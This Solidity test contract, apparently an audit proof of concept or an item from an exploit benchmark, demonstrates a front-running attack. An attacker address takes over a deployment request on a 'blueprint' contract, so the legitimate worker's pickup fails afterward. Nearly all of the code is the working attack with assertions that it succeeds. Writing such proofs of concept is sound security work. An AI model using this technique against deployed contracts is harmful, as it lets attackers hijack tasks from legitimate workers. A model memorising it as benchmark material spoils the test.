// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L04_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);
        _victim(workerAddress);
        _protocol(address(blueprint));

        _registerWorker();

        (bytes32 p1, bytes32 r1) = _createSignedRequest(bytes32(uint256(1)), "proposal-one");
        (bytes32 p2, bytes32 r2) = _createSignedRequest(bytes32(uint256(2)), "proposal-two");

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, p1, r1
        );
        vm.startPrank(workerAddress);
        bool okBefore = _probe("legitWorkerPickup", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "legit pickup before attack failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(p2, r2);

        (, address assigned) = blueprint.requestDeploymentStatus(r2);
        assertEq(assigned, ATTACKER, "attacker was not assigned");

        bytes memory data2 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, p2, r2
        );
        vm.startPrank(workerAddress);
        bool okAfter = _probe("legitWorkerPickup", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "legit pickup after attack succeeded");
    }

    function _registerWorker() private {
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _createSignedRequest(bytes32 projectId, string memory proposal)
        private
        returns (bytes32, bytes32)
    {
        (bytes memory sig, ) = generateSignature(projectId, proposal, "server");
        bytes32 requestId = blueprint.createProjectIDAndDeploymentRequestWithSig(
            projectId, proposal, "server", sig
        );
        return (projectId, requestId);
    }
}
